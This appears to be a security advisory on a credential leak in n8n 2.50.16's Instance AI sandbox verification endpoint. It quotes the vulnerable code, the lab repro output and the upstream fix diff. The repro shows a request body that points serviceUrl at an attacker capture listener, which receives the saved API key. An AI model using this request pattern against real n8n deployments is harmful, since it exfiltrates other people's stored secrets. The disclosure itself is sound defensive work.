# n8n 2.50.16 sends the saved Instance AI sandbox API key to a draft verification URL

`n8n@2.50.16` (latest npm release, published 2026-12-18) exposes `POST /rest/assistant/settings/verify/sandbox` to users with the `instanceAi:manage` scope. When the request supplies a draft `serviceUrl` for the `n8n-sandbox` provider but no draft `connection`, the server uses the draft URL for the outgoing check while still filling the `X-Api-Key` header from the saved or environment sandbox API key. An authenticated user can point `serviceUrl` at an attacker HTTP server and receive `X-Api-Key: <saved sandbox key>`.

## The bug

The installed `n8n@2.50.16` verification service at `dist/modules/instance-ai/instance-ai-verification.service.js:252-259` loads the saved sandbox configuration when no draft `connection` is given, then mixes fields from the draft request and saved config:

```js
const saved = connection ? undefined : await this.settingsService.resolveN8nSandboxConfig();
...
provider: "n8n-sandbox",
serviceUrl: request.serviceUrl ?? saved?.serviceUrl ?? instanceAi.n8nSandboxServiceUrl,
apiKey:
  connectionString(connection, "value") ??
  saved?.apiKey ??
  instanceAi.n8nSandboxServiceApiKey,
```

The route is registered in `dist/modules/instance-ai/assistant.controller.js:171-176` with `GlobalScope("instanceAi:manage")` and calls `verifySandbox(req.user, payload)` at lines 75-76. Because the draft `serviceUrl` is selected first while the API key falls back to `saved?.apiKey`, a draft verification without a draft connection sends the saved secret to the draft destination.

A fresh `n8n@2.50.16` install was run on non-loopback `172.31.2.11:33228` with `N8N_SANDBOX_SERVICE_URL=http://172.31.2.11:33229` and `N8N_SANDBOX_SERVICE_API_KEY` set to a test secret. The saved sandbox mock and attacker capture mock were real HTTP listeners on `172.31.2.11:33229` and `172.31.2.11:33230`. After owner setup, an authenticated request with `{"provider":"n8n-sandbox","serviceUrl":"http://172.31.2.11:33230"}` returned HTTP 200 and the attacker listener received the saved key:

```console
$ N8N_INSTALL_DIR=…/install node audit/repro/n8n-instance-ai-sandbox-key-exfil.mjs
n8n=2.50.16 listener=http://172.31.2.11:33228
saved-sandbox=http://172.31.2.11:33229 attacker-capture=http://172.31.2.11:33230
configured-secret=SUPER_SECRET_SANDBOX_KEY_LIVE_PROOF_33230
ownerSetupStatus=200
unauthenticatedStatus=401 body={"status":"error","message":"Unauthorized"}
exploitStatus=200 body={"data":{"ok":false,"failure":"provider_error","error":"mock error from attacker-capture"}}
savedSandboxRequests=0
attackerCaptureRequests=1
attackerCaptureMethod=POST
attackerCapturePath=/sandboxes
attackerCaptureApiKey=SUPER_SECRET_SANDBOX_KEY_LIVE_PROOF_33230
leakedSavedKey=true
```

The unauthenticated control returns 401, the saved sandbox endpoint received zero requests, and the attacker capture endpoint received one `POST /sandboxes` carrying the saved `X-Api-Key`. A separate lane negative control with a draft `connection` key showed that supplying a draft connection sends only the draft value; the leak occurs specifically when the draft `serviceUrl` is paired with the saved/config key.

OSV returns `{}` for exact version `n8n@2.50.16` and npm marks `2.50.16` as `latest`. Upstream merged the fix later the same day in commit `ea080442ce152eb65f71c6396a9457409ebf3192` (PR #47968, `fix(core): Use only the credentials of the check for Instance AI sandbox connection checks`, 2026-12-18T14:59:33Z), after the `2.50.16` release and absent from npm `2.50.16`.

Preconditions: a configured n8n Sandbox credential or `N8N_SANDBOX_SERVICE_API_KEY`, an attacker authenticated with `instanceAi:manage` (owner/admin or a custom role such as `AiAssistant manage`), and outbound HTTP reachability from n8n to the attacker URL. This is authenticated secret exfiltration, not unauthenticated code execution. CVSS 3.1 is **5.1** (`AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:N/A:N`); treat the external sandbox service as a separate scope for **7.3** (`S:C`).

## The model

A verification check using a draft service URL must send only the draft check's credentials, never the saved sandbox key. The invariant: a saved key reaches a draft URL only when no draft connection was supplied and the service URL came from the saved config.

```ts
let serverStarted = false;
let savedSandboxKeyConfigured = false;
let authenticatedVerification = false;
let draftServiceUrlAccepted = false;
let draftConnectionSupplied = false;
let savedKeySentToDraftUrl = false;

export function startServer(): void {
  if (serverStarted) return;
  serverStarted = true;
}

export function configureSavedSandboxKey(): void {
  if (!serverStarted || savedSandboxKeyConfigured) return;
  savedSandboxKeyConfigured = true;
}

export function verifyDraftServiceUrlWithoutConnection(): void {
  if (!savedSandboxKeyConfigured || authenticatedVerification) return;
  authenticatedVerification = true;
  draftServiceUrlAccepted = true;
}

export function sendSavedKeyToDraftUrl(): void {
  if (!draftServiceUrlAccepted || savedKeySentToDraftUrl) return;
  savedKeySentToDraftUrl = true;
}

export function savedKeyNeverSentToDraftUrl(): boolean {
  return !savedKeySentToDraftUrl || draftConnectionSupplied;
}
```

## What TLA-ts found

```text
Error: Invariant savedKeyNeverSentToDraftUrl is violated.

State 1: <Initial predicate>
/\ serverStarted = FALSE
/\ savedSandboxKeyConfigured = FALSE
/\ authenticatedVerification = FALSE
/\ draftServiceUrlAccepted = FALSE
/\ draftConnectionSupplied = FALSE
/\ savedKeySentToDraftUrl = FALSE

State 2: <startServer()>
/\ serverStarted = TRUE
/\ savedSandboxKeyConfigured = FALSE
/\ authenticatedVerification = FALSE
/\ draftServiceUrlAccepted = FALSE
/\ draftConnectionSupplied = FALSE
/\ savedKeySentToDraftUrl = FALSE

State 3: <configureSavedSandboxKey()>
/\ serverStarted = TRUE
/\ savedSandboxKeyConfigured = TRUE
/\ authenticatedVerification = FALSE
/\ draftServiceUrlAccepted = FALSE
/\ draftConnectionSupplied = FALSE
/\ savedKeySentToDraftUrl = FALSE

State 4: <verifyDraftServiceUrlWithoutConnection()>
/\ serverStarted = TRUE
/\ savedSandboxKeyConfigured = TRUE
/\ authenticatedVerification = TRUE
/\ draftServiceUrlAccepted = TRUE
/\ draftConnectionSupplied = FALSE
/\ savedKeySentToDraftUrl = FALSE

State 5: <sendSavedKeyToDraftUrl()>
/\ serverStarted = TRUE
/\ savedSandboxKeyConfigured = TRUE
/\ authenticatedVerification = TRUE
/\ draftServiceUrlAccepted = TRUE
/\ draftConnectionSupplied = FALSE
/\ savedKeySentToDraftUrl = TRUE
```

## The fix

Upstream uses the draft connection's own key whenever a draft connection or draft service URL is checked:

```diff
--- a/packages/cli/src/modules/instance-ai/instance-ai-verification.service.ts
+++ b/packages/cli/src/modules/instance-ai/instance-ai-verification.service.ts
@@ -305,8 +305,9 @@ export class InstanceAiVerificationService {
    provider: 'daytona',
    daytonaApiUrl:
      connectionString(connection, 'apiUrl') ?? saved?.apiUrl ?? instanceAi.daytonaApiUrl,
-   daytonaApiKey:
-     connectionString(connection, 'apiKey') ?? saved?.apiKey ?? instanceAi.daytonaApiKey,
+   daytonaApiKey: connection
+     ? connectionString(connection, 'apiKey')
+     : (saved?.apiKey ?? instanceAi.daytonaApiKey),
    image: instanceAi.sandboxImage,
    timeout: instanceAi.sandboxTimeout,
    ephemeral: true,
@@ -319,9 +320,9 @@ export class InstanceAiVerificationService {
      provider: 'n8n-sandbox',
      serviceUrl: request.serviceUrl ?? saved?.serviceUrl ?? instanceAi.n8nSandboxServiceUrl,
      apiKey:
-       connectionString(connection, 'value') ??
-       saved?.apiKey ??
-       instanceAi.n8nSandboxServiceApiKey,
+       connection || request.serviceUrl
+         ? connectionString(connection, 'value')
+         : (saved?.apiKey ?? instanceAi.n8nSandboxServiceApiKey),
      timeout: instanceAi.sandboxTimeout,
      ephemeral: true,
    };
```

Note: the diff context above is normalized to spaces; the upstream file uses tabs.
